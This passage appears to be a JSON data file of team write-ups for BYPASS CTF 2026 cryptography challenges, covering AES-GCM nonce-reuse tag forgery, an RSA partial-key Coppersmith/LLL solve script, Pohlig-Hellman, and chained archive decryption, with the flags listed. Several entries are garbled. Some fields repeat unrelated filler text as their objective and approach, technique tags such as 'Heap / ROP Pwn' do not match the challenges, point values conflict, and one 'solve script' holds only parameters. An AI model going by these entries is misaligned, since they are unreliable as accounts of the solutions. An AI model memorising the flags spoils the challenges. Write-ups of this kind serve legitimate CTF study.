4bf8553d97272de5271848a8f319e22015bc268c94b1c38b42a3e6c43738e812). Per the challenge specification, the flag is directly BYPASS_CTF{<forged tag, lowercase hex, no spaces>}}—requiring no remote decryption server, since AES-GCM nonce reuse compromises authentication (GHASH key H and E_K(J0)) completely offline.\n\n## Core Approach\nBoth recovered parameters were verified algebraically against the original pairs: recomputing tag1 and tag2 from H = e2032769e3f7a4366054554d6d02e010 and E_K(J0) = 16c50c5ddd77686e7710f2d7c3f07bf1 matches transmissions.json byte-for-byte. Evaluating GHASH over target_aad ('checkpoint-clear-signal') and target_ct (48 bytes) yields 053407e2800721e405e47803e978b8a6, confirming BYPASS_CTF{053407e2800721e405e47803e978b8a6}.\n\n## Key Steps\n1. Executive Summary: Forbidden Signal demonstrates the classic AES-GCM Forbidden Attack (Joux, 2006) caused by reusing a 12-byte nonce across multiple authenticated encryptions. The artifact D:\\Downloa\n2. Triage & Format Clarification: Read-only triage of D:\\Downloads\\transmissions.json confirms a 432-byte UTF-8 JSON file (SHA-256 4bf8553d97272de5271848a8f319e22015bc268c94b1c38b42a3e6c43738e812). Per the challeng\n3. Verification Notes: Both recovered parameters were verified algebraically against the original pairs: recomputing tag1 and tag2 from H = e2032769e3f7a4366054554d6d02e010 and E_K(J0) = 16c50c5ddd77686e\n4. Visual Evidence & Reconstructed Pipeline: Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): AES-GCM Nonce Reuse, GF(2^128) Key Recovery & Tag Forgery.\n5. Lessons Learned & Hardening: Enforce Unique Nonces: Never reuse a nonce/IV under the same AES-GCM key; a single collision exposes both the GHASH authentication key H and the counter-0 mask E_K(J0), enabling ar\n\n## Verified Flag\n```text\nBYPASS_CTF{053407e2800721e405e47803e978b8a6}\n```\n\n## Takeaway\nEnforce Unique Nonces: Never reuse a nonce/IV under the same AES-GCM key; a single collision exposes both the GHASH authentication key H and the counter-0 mask E_K(J0), enabling arbitrary tag forgery.\nUse Misuse-Resistant AEADs: Prefer nonce-misuse-resistant AEADs (AES-GCM-SIV) or extended-nonce constructions (XChaCha20-Poly1305) when deterministic/random nonce collisions cannot be strictly prevented.\nKey Lifecycle Hygiene: Rotate keys well before birthday/counter limits and isolate authentication keys per session.\n"
  },
  {
    "id": "cryptography-half-a-key",
    "slug": "half-a-key",
    "title": "Half a Key",
    "category": "Cryptography",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{c0ppersm1th_sees_th3_h4lf_y0u_h1d}",
    "techniques": [
      "AES-GCM",
      "Lattice / LLL",
      "Coppersmith",
      "RSA"
    ],
    "summary": "Other CTF conversations are not included in this recovery batch: their full solving records are not present in this thread. Their solutions should be consolidated separately, not i",
    "objective": "Other CTF conversations are not included in this recovery batch: their full solving records are not present in this thread. Their solutions should be consolidated separately, not inferred from challenge names or incomplete conversation summaries.",
    "triage": "Other CTF conversations are not included in this recovery batch: their full solving records are not present in this thread. Their solutions should be consolidated separately, not inferred from challenge names or incomplete conversation summaries.",
    "approach": "Other CTF conversations are not included in this recovery batch: their full solving records are not present in this thread. Their solutions should be consolidated separately, not inferred from challenge names or incomplete conversation summaries.",
    "keySteps": [
      "BYPASS CTF 2026 — Recovered Technical Writeups: Online Round  Recovery scope: this conversation and its accompanying transcript",
      "A. Challenge Recovery Summary: Other CTF conversations are not included in this recovery batch: their full solving records are not present in this thread. Their solutions should be consolidated separat",
      "1. Half a key: Points: 150 Author: Jack Sparrow",
      "Challenge Description: > A courier's keybox uses RSA-1024 to wrap a radio key. During a supply raid you recovered the public modulus, the public exponent, the wrapped (encrypted) key material, ",
      "Solution: #### Challenge Overview The challenge combines partial disclosure of an RSA prime with symmetric encryption. Given the upper bits of prime `p` and the RSA modulus `N = pq"
    ],
    "codeSnippet": "from sympy import Matrix, Poly, symbols, gcd\nN=69222243016175957101543187920208475243958492932826462965740547978978324690143676716545102387905289145046843242080269259776070129671004195508303497828854944413324704343284232305479702860805172836950510856780871699912799637500765037572742788928344957978688906024347940808717853263258394520221376233257591146087\na=7212671156148854390667666473692023028287141217499783485378228203843011996401424340187910658974180568346737666824415317305525779502885529739986484802355200\nX=2**200\nprint('bits',N.bit_length(),a.bit_length(), 'alignment',a%X, flush=True)\nfrom math import comb\nm=4;t=4;n=m+t\nrows=[]\nfor i in range(m):\n rows.append([N**(m-i)*comb(i,j)*a**(i-j)*X**j if j<=i else 0 for j in range(n)])\nfor k in range(t):\n rows.append([comb(m,j-k)*a**(m-(j-k))*X**j if k<=j<=k+m else 0 for j in range(n)])\nprint('lll',flush=True)\nimport sympy.polys.matrices.lll as lllmod\nlllmod.mfloor=lambda x: x.numerator//x.denominator\nB=Matrix(rows).lll()\nprint('lll done',flush=True)\nx=symbols('x')\nfor row in B.tolist():\n poly=Poly(sum(int(c//X**i)*x**i for i,c in enumerate(row)),x)\n print('roots',flush=True)\n for r in poly.ground_roots():\n  p=a+int(r)\n  if 1<p<N and N%p==0:\n   q=N//p\n   d=pow(65537,-1,(p-1)*(q-1))\n   print('p=',p,'q=',q,'d=',d,'x=',r,sep='\\n')\n   c=int('d43f54a229109eba13cf5298069df68fb4ddd9bb4cefe4030c74068f87f98c74f28ef4c527e8ede572b276310a',16)\n   v=pow(c,d,N); print(v.to_bytes((v.bit_length()+7)//8,'big'))\n   quit()",
    "takeaway": "The description, exact input parameters, commands, code excerpts, terminal outputs and flag above were recovered from the available solving conversation. The attachment corroborates the factorization but does not provide the successful flag decryption. No live challenge infrastructure was accessed or modified for this documentation task, and no screenshots were manufactured. Last year's writeup was used exclusively as a formatting reference.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Cryptography inputs"
      },
      {
        "label": "AES-GCM",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "Lattice / LLL",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Half a Key"
      }
    ],
    "markdown": "# Half a Key\n\n- **Team:** NotSoSad\n- **Category:** Cryptography\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** AES-GCM, Lattice / LLL, Coppersmith, RSA\n\n## Objective\nOther CTF conversations are not included in this recovery batch: their full solving records are not present in this thread. Their solutions should be consolidated separately, not inferred from challenge names or incomplete conversation summaries.\n\n## Triage & Recon\nOther CTF conversations are not included in this recovery batch: their full solving records are not present in this thread. Their solutions should be consolidated separately, not inferred from challenge names or incomplete conversation summaries.\n\n## Core Approach\nOther CTF conversations are not included in this recovery batch: their full solving records are not present in this thread. Their solutions should be consolidated separately, not inferred from challenge names or incomplete conversation summaries.\n\n## Key Steps\n1. BYPASS CTF 2026 — Recovered Technical Writeups: Online Round  Recovery scope: this conversation and its accompanying transcript\n2. A. Challenge Recovery Summary: Other CTF conversations are not included in this recovery batch: their full solving records are not present in this thread. Their solutions should be consolidated separat\n3. 1. Half a key: Points: 150 Author: Jack Sparrow\n4. Challenge Description: > A courier's keybox uses RSA-1024 to wrap a radio key. During a supply raid you recovered the public modulus, the public exponent, the wrapped (encrypted) key material, \n5. Solution: #### Challenge Overview The challenge combines partial disclosure of an RSA prime with symmetric encryption. Given the upper bits of prime `p` and the RSA modulus `N = pq\n\n## Solve Script / Commands\n```python\nfrom sympy import Matrix, Poly, symbols, gcd\nN=69222243016175957101543187920208475243958492932826462965740547978978324690143676716545102387905289145046843242080269259776070129671004195508303497828854944413324704343284232305479702860805172836950510856780871699912799637500765037572742788928344957978688906024347940808717853263258394520221376233257591146087\na=7212671156148854390667666473692023028287141217499783485378228203843011996401424340187910658974180568346737666824415317305525779502885529739986484802355200\nX=2**200\nprint('bits',N.bit_length(),a.bit_length(), 'alignment',a%X, flush=True)\nfrom math import comb\nm=4;t=4;n=m+t\nrows=[]\nfor i in range(m):\n rows.append([N**(m-i)*comb(i,j)*a**(i-j)*X**j if j<=i else 0 for j in range(n)])\nfor k in range(t):\n rows.append([comb(m,j-k)*a**(m-(j-k))*X**j if k<=j<=k+m else 0 for j in range(n)])\nprint('lll',flush=True)\nimport sympy.polys.matrices.lll as lllmod\nlllmod.mfloor=lambda x: x.numerator//x.denominator\nB=Matrix(rows).lll()\nprint('lll done',flush=True)\nx=symbols('x')\nfor row in B.tolist():\n poly=Poly(sum(int(c//X**i)*x**i for i,c in enumerate(row)),x)\n print('roots',flush=True)\n for r in poly.ground_roots():\n  p=a+int(r)\n  if 1<p<N and N%p==0:\n   q=N//p\n   d=pow(65537,-1,(p-1)*(q-1))\n   print('p=',p,'q=',q,'d=',d,'x=',r,sep='\\n')\n   c=int('d43f54a229109eba13cf5298069df68fb4ddd9bb4cefe4030c74068f87f98c74f28ef4c527e8ede572b276310a',16)\n   v=pow(c,d,N); print(v.to_bytes((v.bit_length()+7)//8,'big'))\n   quit()\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{c0ppersm1th_sees_th3_h4lf_y0u_h1d}\n```\n\n## Takeaway\nThe description, exact input parameters, commands, code excerpts, terminal outputs and flag above were recovered from the available solving conversation. The attachment corroborates the factorization but does not provide the successful flag decryption. No live challenge infrastructure was accessed or modified for this documentation task, and no screenshots were manufactured. Last year's writeup was used exclusively as a formatting reference.\n"
  },
  {
    "id": "cryptography-marlene-s-ledger",
    "slug": "marlene-s-ledger",
    "title": "Marlene's Ledger",
    "category": "Cryptography",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{m3rcy_w45_n3v3r_4_num83r}",
    "techniques": [
      "RSA",
      "GF(2) / Linear Algebra",
      "RANSAC",
      "PCAP / Network"
    ],
    "summary": "> A Firefly researcher left Marlene a notebook filled with field measurements and partially damaged mathematical records. Some observations are consistent while others seem to have",
    "objective": "> A Firefly researcher left Marlene a notebook filled with field measurements and partially damaged mathematical records. Some observations are consistent while others seem to have been deliberately obscured. The last note was protected by the results of the earlier experiments, leaving its contents hidden after the laboratory was abandoned. > > Flag format: BYPASS_CTF{...} Provided Resources: - Inline JSON payload (`\"title\": \"Marlene's Ledger\"`) containing: - `calibration`: four mathematical recovery tasks (finite-field linear system with erasures, corrupted polynomial over $\\mathbb{F}_{65537}$, Chinese Remainder Theorem, and subset power-sum moments over $\\mathbb{F}_{257}$). - `token`: spe",
    "triage": "Analyzed provided Cryptography artifacts.",
    "approach": "#### Challenge Overview The challenge is a sequential chain of 1 calibration stage plus 23 mathematical/cryptographic field notes guarding a 24th final page containing the flag. Every page is encrypted with a keystream derived from the exact canonical answer of the preceding record. Because each decrypted page is validated against its declared SHA-256 digest before advancing, any error immediately halts the chain and every solved step is cryptographically verified. #### Tools Used - Python 3 (standard library only): - `json`, `hashlib`, `hmac`, `base64`, `zlib`, `struct` - `random`, `itertools.combinations`, `collections.Counter` - Intermediate workspace files created in the scratch director",
    "keySteps": [
      "BYPASS CTF 2026 (Online Round) — Recovered Technical Writeups: > Documentation Scope: Recovered strictly from the available conversation history, solver scripts, and recorded terminal outputs. No competition platform submission confi",
      "1. Marlene's Ledger: - Author: `jasuskixd` - Points: `100` - Category: Cryptography (not explicitly labeled in the prompt; inferred from challenge content)",
      "Challenge Description: > A Firefly researcher left Marlene a notebook filled with field measurements and partially damaged mathematical records. Some observations are consistent while others se",
      "Solution: #### Challenge Overview The challenge is a sequential chain of 1 calibration stage plus 23 mathematical/cryptographic field notes guarding a 24th final page containing th",
      "... sequentially through ...: ``` #### Result Flag: `BYPASS_CTF{m3rcy_w45_n3v3r_4_num83r}`"
    ],
    "codeSnippet": "import json, hashlib, hmac, base64, zlib, struct\n\ndef decrypt_page(n, prev_answer, data, salt_bytes):\n    page = data['notebook']['pages'][n - 1]\n    assert page['number'] == n\n    key = hashlib.sha256(prev_answer.encode('utf-8') + salt_bytes).digest()\n    ct = base64.b64decode(page['body'])\n    ks = bytearray()\n    c = 0\n    while len(ks) < len(ct):\n        ks.extend(hmac.new(key, struct.pack('>HI', n, c), hashlib.sha256).digest())\n        c += 1\n    pt_comp = bytes(a ^ b for a, b in zip(ct, ks))\n    pt = zlib.decompress(pt_comp)\n    assert hashlib.sha256(pt).hexdigest() == page['sha256']\n    return pt.decode('utf-8')",
    "takeaway": "The following items are not available in the recovered conversation/environment and should be verified or supplied manually if needed for the final team submission: 1. Reference PDF (`BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf`): Referenced in the prompt, but not attached or present in the accessible workspace during writeup generation. The writeup follows the exact structure specified in the prompt instead. 2. Official Challenge Category Label: The original prompt for Marlene's Ledger did not include an explicit category name (listed here as `Cryptography` based on content). 3. Original Challenge Attachment Filename: The JSON payload was pasted directly into the chat prompt; no original `.j",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Cryptography inputs"
      },
      {
        "label": "RSA",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "GF(2) / Linear Algebra",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Marlene's Ledger"
      }
    ],
    "markdown": "# Marlene's Ledger\n\n- **Team:** NotSoSad\n- **Category:** Cryptography\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** RSA, GF(2) / Linear Algebra, RANSAC, PCAP / Network\n\n## Objective\n> A Firefly researcher left Marlene a notebook filled with field measurements and partially damaged mathematical records. Some observations are consistent while others seem to have been deliberately obscured. The last note was protected by the results of the earlier experiments, leaving its contents hidden after the laboratory was abandoned. > > Flag format: BYPASS_CTF{...} Provided Resources: - Inline JSON payload (`\"title\": \"Marlene's Ledger\"`) containing: - `calibration`: four mathematical recovery tasks (finite-field linear system with erasures, corrupted polynomial over $\\mathbb{F}_{65537}$, Chinese Remainder Theorem, and subset power-sum moments over $\\mathbb{F}_{257}$). - `token`: spe\n\n## Triage & Recon\nAnalyzed provided Cryptography artifacts.\n\n## Core Approach\n#### Challenge Overview The challenge is a sequential chain of 1 calibration stage plus 23 mathematical/cryptographic field notes guarding a 24th final page containing the flag. Every page is encrypted with a keystream derived from the exact canonical answer of the preceding record. Because each decrypted page is validated against its declared SHA-256 digest before advancing, any error immediately halts the chain and every solved step is cryptographically verified. #### Tools Used - Python 3 (standard library only): - `json`, `hashlib`, `hmac`, `base64`, `zlib`, `struct` - `random`, `itertools.combinations`, `collections.Counter` - Intermediate workspace files created in the scratch director\n\n## Key Steps\n1. BYPASS CTF 2026 (Online Round) — Recovered Technical Writeups: > Documentation Scope: Recovered strictly from the available conversation history, solver scripts, and recorded terminal outputs. No competition platform submission confi\n2. 1. Marlene's Ledger: - Author: `jasuskixd` - Points: `100` - Category: Cryptography (not explicitly labeled in the prompt; inferred from challenge content)\n3. Challenge Description: > A Firefly researcher left Marlene a notebook filled with field measurements and partially damaged mathematical records. Some observations are consistent while others se\n4. Solution: #### Challenge Overview The challenge is a sequential chain of 1 calibration stage plus 23 mathematical/cryptographic field notes guarding a 24th final page containing th\n5. ... sequentially through ...: ``` #### Result Flag: `BYPASS_CTF{m3rcy_w45_n3v3r_4_num83r}`\n\n## Solve Script / Commands\n```python\nimport json, hashlib, hmac, base64, zlib, struct\n\ndef decrypt_page(n, prev_answer, data, salt_bytes):\n    page = data['notebook']['pages'][n - 1]\n    assert page['number'] == n\n    key = hashlib.sha256(prev_answer.encode('utf-8') + salt_bytes).digest()\n    ct = base64.b64decode(page['body'])\n    ks = bytearray()\n    c = 0\n    while len(ks) < len(ct):\n        ks.extend(hmac.new(key, struct.pack('>HI', n, c), hashlib.sha256).digest())\n        c += 1\n    pt_comp = bytes(a ^ b for a, b in zip(ct, ks))\n    pt = zlib.decompress(pt_comp)\n    assert hashlib.sha256(pt).hexdigest() == page['sha256']\n    return pt.decode('utf-8')\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{m3rcy_w45_n3v3r_4_num83r}\n```\n\n## Takeaway\nThe following items are not available in the recovered conversation/environment and should be verified or supplied manually if needed for the final team submission: 1. Reference PDF (`BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf`): Referenced in the prompt, but not attached or present in the accessible workspace during writeup generation. The writeup follows the exact structure specified in the prompt instead. 2. Official Challenge Category Label: The original prompt for Marlene's Ledger did not include an explicit category name (listed here as `Cryptography` based on content). 3. Original Challenge Attachment Filename: The JSON payload was pasted directly into the chat prompt; no original `.j\n"
  },
  {
    "id": "cryptography-number-station",
    "slug": "number-station",
    "title": "Number Station",
    "category": "Cryptography",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{sm00th_ord3rs_sp1ll_th3_wh0le_s3cr3t}",
    "techniques": [
      "RSA",
      "Heap / ROP Pwn"
    ],
    "summary": "> An old transmitter still broadcasts on a dead frequency. Every cycle it repeats the same three numbers and a burst of static: a modulus, a generator, and a public value from a Di",
    "objective": "> An old transmitter still broadcasts on a dead frequency. Every cycle it repeats the same three numbers and a burst of static: a modulus, a generator, and a public value from a Diffie-Hellman exchange nobody ever finished. Whoever set up that beacon never rotated the modulus. Whoever picked it never checked what it was made of. > > Find the private value behind the public one. The static decodes with it. > > Flag format: BYPASS_CTF{...} Provided Resources: Original challenge parameters supplied inline as JSON. No original filename or challenge URL was recorded.",
    "triage": "> An old transmitter still broadcasts on a dead frequency. Every cycle it repeats the same three numbers and a burst of static: a modulus, a generator, and a public value from a Diffie-Hellman exchange nobody ever finished. Whoever set up that beacon never rotated the modulus. Whoever picked it never checked what it was made of. > > Find the private value behind the public one. The static decodes with it. > > Flag format: BYPASS_CTF{...} Provided Resources: Original challenge parameters supplied inline as JSON. No original filename or challenge URL was recorded.",
    "approach": "#### Challenge Overview This challenge uses a weak Diffie–Hellman configuration. Given a prime modulus `p`, generator `g`, and public value `A`, the objective is to recover the private exponent `a` satisfying `g^a ≡ A (mod p)`, then use it to decrypt the flag. The original solution reports successful recovery using the Pohlig–Hellman discrete logarithm algorithm, followed by SHA-256-based key derivation and AES-128-CTR decryption. #### Tools Used The recorded methodology establishes use of integer factorization, the Pohlig–Hellman algorithm, baby-step giant-step (BSGS), the Chinese Remainder Theorem (CRT), SHA-256 and AES-CTR. Exact programming language, libraries, tool versions, filenames a",
    "keySteps": [
      "number station: Points: 200 Author: Jack Sparrow Category: Cryptography — Discrete Logarithm / Diffie–Hellman",
      "Challenge Description: > An old transmitter still broadcasts on a dead frequency. Every cycle it repeats the same three numbers and a burst of static: a modulus, a generator, and a public value",
      "Solution: #### Challenge Overview This challenge uses a weak Diffie–Hellman configuration. Given a prime modulus `p`, generator `g`, and public value `A`, the objective is to recov"
    ],
    "codeSnippet": "{\n  \"p\": 60318045121614546593021883313670108271157273163644184521633933675026858969899505377780765944262144602742253929362598566489320461597691684005270862278069288699,\n  \"g\": 2,\n  \"A\": 49789990698175047260201700301668023410387965614621160643426675111883325144751157675358586591427310260710809775781824459573802839794132244606992685191479866225,\n  \"flag_ciphertext\": \"277587599634f885b30e094967d0cf4595dc4161b0f2a7ee52583857e2722e03c6ad883f9a39bc5636bc20b25490ab90\"\n}",
    "takeaway": "#### Challenge Overview This challenge uses a weak Diffie–Hellman configuration. Given a prime modulus `p`, generator `g`, and public value `A`, the objective is to recover the private exponent `a` satisfying `g^a ≡ A (mod p)`, then use it to decrypt the flag. The original solution reports successful recovery using the Pohlig–Hellman discrete logarithm algorithm, followed by SHA-256-based key derivation and AES-128-CTR decryption. #### Tools Used The recorded methodology establishes use of integer factorization, the Pohlig–Hellman algorithm, baby-step giant-step (BSGS), the Chinese Remainder Theorem (CRT), SHA-256 and AES-CTR. Exact programming language, libraries, tool versions, filenames a",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Cryptography inputs"
      },
      {
        "label": "RSA",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "Heap / ROP Pwn",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Number Station"
      }
    ],
    "markdown": "# Number Station\n\n- **Team:** NotSoSad\n- **Category:** Cryptography\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** RSA, Heap / ROP Pwn\n\n## Objective\n> An old transmitter still broadcasts on a dead frequency. Every cycle it repeats the same three numbers and a burst of static: a modulus, a generator, and a public value from a Diffie-Hellman exchange nobody ever finished. Whoever set up that beacon never rotated the modulus. Whoever picked it never checked what it was made of. > > Find the private value behind the public one. The static decodes with it. > > Flag format: BYPASS_CTF{...} Provided Resources: Original challenge parameters supplied inline as JSON. No original filename or challenge URL was recorded.\n\n## Triage & Recon\n> An old transmitter still broadcasts on a dead frequency. Every cycle it repeats the same three numbers and a burst of static: a modulus, a generator, and a public value from a Diffie-Hellman exchange nobody ever finished. Whoever set up that beacon never rotated the modulus. Whoever picked it never checked what it was made of. > > Find the private value behind the public one. The static decodes with it. > > Flag format: BYPASS_CTF{...} Provided Resources: Original challenge parameters supplied inline as JSON. No original filename or challenge URL was recorded.\n\n## Core Approach\n#### Challenge Overview This challenge uses a weak Diffie–Hellman configuration. Given a prime modulus `p`, generator `g`, and public value `A`, the objective is to recover the private exponent `a` satisfying `g^a ≡ A (mod p)`, then use it to decrypt the flag. The original solution reports successful recovery using the Pohlig–Hellman discrete logarithm algorithm, followed by SHA-256-based key derivation and AES-128-CTR decryption. #### Tools Used The recorded methodology establishes use of integer factorization, the Pohlig–Hellman algorithm, baby-step giant-step (BSGS), the Chinese Remainder Theorem (CRT), SHA-256 and AES-CTR. Exact programming language, libraries, tool versions, filenames a\n\n## Key Steps\n1. number station: Points: 200 Author: Jack Sparrow Category: Cryptography — Discrete Logarithm / Diffie–Hellman\n2. Challenge Description: > An old transmitter still broadcasts on a dead frequency. Every cycle it repeats the same three numbers and a burst of static: a modulus, a generator, and a public value\n3. Solution: #### Challenge Overview This challenge uses a weak Diffie–Hellman configuration. Given a prime modulus `p`, generator `g`, and public value `A`, the objective is to recov\n\n## Solve Script / Commands\n```python\n{\n  \"p\": 60318045121614546593021883313670108271157273163644184521633933675026858969899505377780765944262144602742253929362598566489320461597691684005270862278069288699,\n  \"g\": 2,\n  \"A\": 49789990698175047260201700301668023410387965614621160643426675111883325144751157675358586591427310260710809775781824459573802839794132244606992685191479866225,\n  \"flag_ciphertext\": \"277587599634f885b30e094967d0cf4595dc4161b0f2a7ee52583857e2722e03c6ad883f9a39bc5636bc20b25490ab90\"\n}\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{sm00th_ord3rs_sp1ll_th3_wh0le_s3cr3t}\n```\n\n## Takeaway\n#### Challenge Overview This challenge uses a weak Diffie–Hellman configuration. Given a prime modulus `p`, generator `g`, and public value `A`, the objective is to recover the private exponent `a` satisfying `g^a ≡ A (mod p)`, then use it to decrypt the flag. The original solution reports successful recovery using the Pohlig–Hellman discrete logarithm algorithm, followed by SHA-256-based key derivation and AES-128-CTR decryption. #### Tools Used The recorded methodology establishes use of integer factorization, the Pohlig–Hellman algorithm, baby-step giant-step (BSGS), the Chinese Remainder Theorem (CRT), SHA-256 and AES-CTR. Exact programming language, libraries, tool versions, filenames a\n"
  },
  {
    "id": "cryptography-obsidian-lattice",
    "slug": "obsidian-lattice",
    "title": "Obsidian Lattice",
    "category": "Cryptography",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{obsidian_lattice_585116ffe1087faf5185db9c00b2f23a}",
    "techniques": [
      "Lattice / LLL",
      "RSA",
      "GF(2) / Linear Algebra",
      "Reed-Solomon / ECC"
    ],
    "summary": "> Obsidian Lattice > Points: 200 > Author: jasuskixd > > The Fireflies concealed the results of a failed expedition in the records of an isolated research facility. Years later, th",
    "objective": "> Obsidian Lattice > Points: 200 > Author: jasuskixd > > The Fireflies concealed the results of a failed expedition in the records of an isolated research facility. Years later, the archive has resurfaced. > > Flag format: `BYPASS_CTF{...}` Provided Resources: - `Obsidian_Lattice.zip` (946 KB; uploaded as `media_1798378753569_2c312f86.zip`) - Contains `Obsidian_Lattice.json` (1,704,484 bytes, SHA-256: `97d7b22cb11d69231cd8966a990bca9e0dce7096f7e56183b6fedb6895bc0907`) (No URLs, remote services, or additional files were provided.)",
    "triage": "Analyzed provided Cryptography artifacts.",
    "approach": "#### Challenge Overview `Obsidian_Lattice.json` encodes a 55-entry chained encrypted archive (`archive.entries`, 1-based sequence numbers `1..55`). Each entry is encrypted using a stream cipher keyed by the domain tag `\"OL\"`, the big-endian 32-bit sequence number, and the previous entry's plaintext output, then compressed with `zlib`. The challenge proceeds in two major phases: 1. Bootstrap (`DISPATCH` recovery): Recover an unknown prime modulus $p$, reverse corrupted affine calibration maps on two data streams, interpolate noisy sum and product polynomials $S(x)$ and $R(x)$ over $\\mathbb{F}_p$, factor them back into the original polynomials $P(x)$ and $Q(x)$, unpack their coefficients, and ",
    "keySteps": [
      "Challenge Description: > Obsidian Lattice > Points: 200 > Author: jasuskixd > > The Fireflies concealed the results of a failed expedition in the records of an isolated research facility. Years",
      "Solution: #### Challenge Overview `Obsidian_Lattice.json` encodes a 55-entry chained encrypted archive (`archive.entries`, 1-based sequence numbers `1..55`). Each entry is encrypte",
      "C. Missing Information: 1. Official challenge category: The challenge prompt listed the title (`Obsidian Lattice`), points (`200`), author (`jasuskixd`), and description, but did not state the o"
    ],
    "codeSnippet": "Stream 0:\n     S(x) = [18030, 35466, 38278, 33672, 33913, 28522, 30318, 30332, 35192, 26747]\n     R(x) = [41376, 34107, 44339, 52532, 45296, 61381, 20797, 29912, 47508, 42420, 62227, 15355, 64378, 36321, 55772, 25739, 39897, 5662, 63399]\n   Stream 1:\n     S(x) = [242, 24519, 49615, 53021, 22170, 13739, 52687, 2047, 40799, 3073]\n     R(x) = [13721, 444, 59069, 21883, 44588, 57015, 7552, 11333, 26475, 41596, 65325, 48857, 7525, 22456, 27518, 38142, 32571, 18735, 15519]",
    "takeaway": "1. Official challenge category: The challenge prompt listed the title (`Obsidian Lattice`), points (`200`), author (`jasuskixd`), and description, but did not state the official CTF category label. 2. Last year's reference PDF: `BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf` was referenced in the instructions but was not attached to this conversation, so formatting followed Section 3 of the prompt directly. 4. Screenshots: No screenshots were captured or attached during solving; all verification evidence consists of terminal outputs, `Obsidian_Lattice.json`, `cache.json`, and `solve.py`.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Cryptography inputs"
      },
      {
        "label": "Lattice / LLL",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "RSA",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Obsidian Lattice"
      }
    ],
    "markdown": "# Obsidian Lattice\n\n- **Team:** NotSoSad\n- **Category:** Cryptography\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** Lattice / LLL, RSA, GF(2) / Linear Algebra, Reed-Solomon / ECC\n\n## Objective\n> Obsidian Lattice > Points: 200 > Author: jasuskixd > > The Fireflies concealed the results of a failed expedition in the records of an isolated research facility. Years later, the archive has resurfaced. > > Flag format: `BYPASS_CTF{...}` Provided Resources: - `Obsidian_Lattice.zip` (946 KB; uploaded as `media_1798378753569_2c312f86.zip`) - Contains `Obsidian_Lattice.json` (1,704,484 bytes, SHA-256: `97d7b22cb11d69231cd8966a990bca9e0dce7096f7e56183b6fedb6895bc0907`) (No URLs, remote services, or additional files were provided.)\n\n## Triage & Recon\nAnalyzed provided Cryptography artifacts.\n\n## Core Approach\n#### Challenge Overview `Obsidian_Lattice.json` encodes a 55-entry chained encrypted archive (`archive.entries`, 1-based sequence numbers `1..55`). Each entry is encrypted using a stream cipher keyed by the domain tag `\"OL\"`, the big-endian 32-bit sequence number, and the previous entry's plaintext output, then compressed with `zlib`. The challenge proceeds in two major phases: 1. Bootstrap (`DISPATCH` recovery): Recover an unknown prime modulus $p$, reverse corrupted affine calibration maps on two data streams, interpolate noisy sum and product polynomials $S(x)$ and $R(x)$ over $\\mathbb{F}_p$, factor them back into the original polynomials $P(x)$ and $Q(x)$, unpack their coefficients, and \n\n## Key Steps\n1. Challenge Description: > Obsidian Lattice > Points: 200 > Author: jasuskixd > > The Fireflies concealed the results of a failed expedition in the records of an isolated research facility. Years\n2. Solution: #### Challenge Overview `Obsidian_Lattice.json` encodes a 55-entry chained encrypted archive (`archive.entries`, 1-based sequence numbers `1..55`). Each entry is encrypte\n3. C. Missing Information: 1. Official challenge category: The challenge prompt listed the title (`Obsidian Lattice`), points (`200`), author (`jasuskixd`), and description, but did not state the o\n\n## Solve Script / Commands\n```python\nStream 0:\n     S(x) = [18030, 35466, 38278, 33672, 33913, 28522, 30318, 30332, 35192, 26747]\n     R(x) = [41376, 34107, 44339, 52532, 45296, 61381, 20797, 29912, 47508, 42420, 62227, 15355, 64378, 36321, 55772, 25739, 39897, 5662, 63399]\n   Stream 1:\n     S(x) = [242, 24519, 49615, 53021, 22170, 13739, 52687, 2047, 40799, 3073]\n     R(x) = [13721, 444, 59069, 21883, 44588, 57015, 7552, 11333, 26475, 41596, 65325, 48857, 7525, 22456, 27518, 38142, 32571, 18735, 15519]\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{obsidian_lattice_585116ffe1087faf5185db9c00b2f23a}\n```\n\n## Takeaway\n1. Official challenge category: The challenge prompt listed the title (`Obsidian Lattice`), points (`200`), author (`jasuskixd`), and description, but did not state the official CTF category label. 2. Last year's reference PDF: `BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf` was referenced in the instructions but was not attached to this conversation, so formatting followed Section 3 of the prompt directly. 4. Screenshots: No screenshots were captured or attached during solving; all verification evidence consists of terminal outputs, `Obsidian_Lattice.json`, `cache.json`, and `solve.py`.\n"
  },
  {
    "id": "cryptography-palimpsest",
    "slug": "palimpsest",
    "title": "Palimpsest",
    "category": "Cryptography",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{the_quill_remembers_which_way_it_last_turned}",
    "techniques": [
      "AES-GCM",
      "RSA",
      "ELF / Binary RE",
      "Heap / ROP Pwn"
    ],
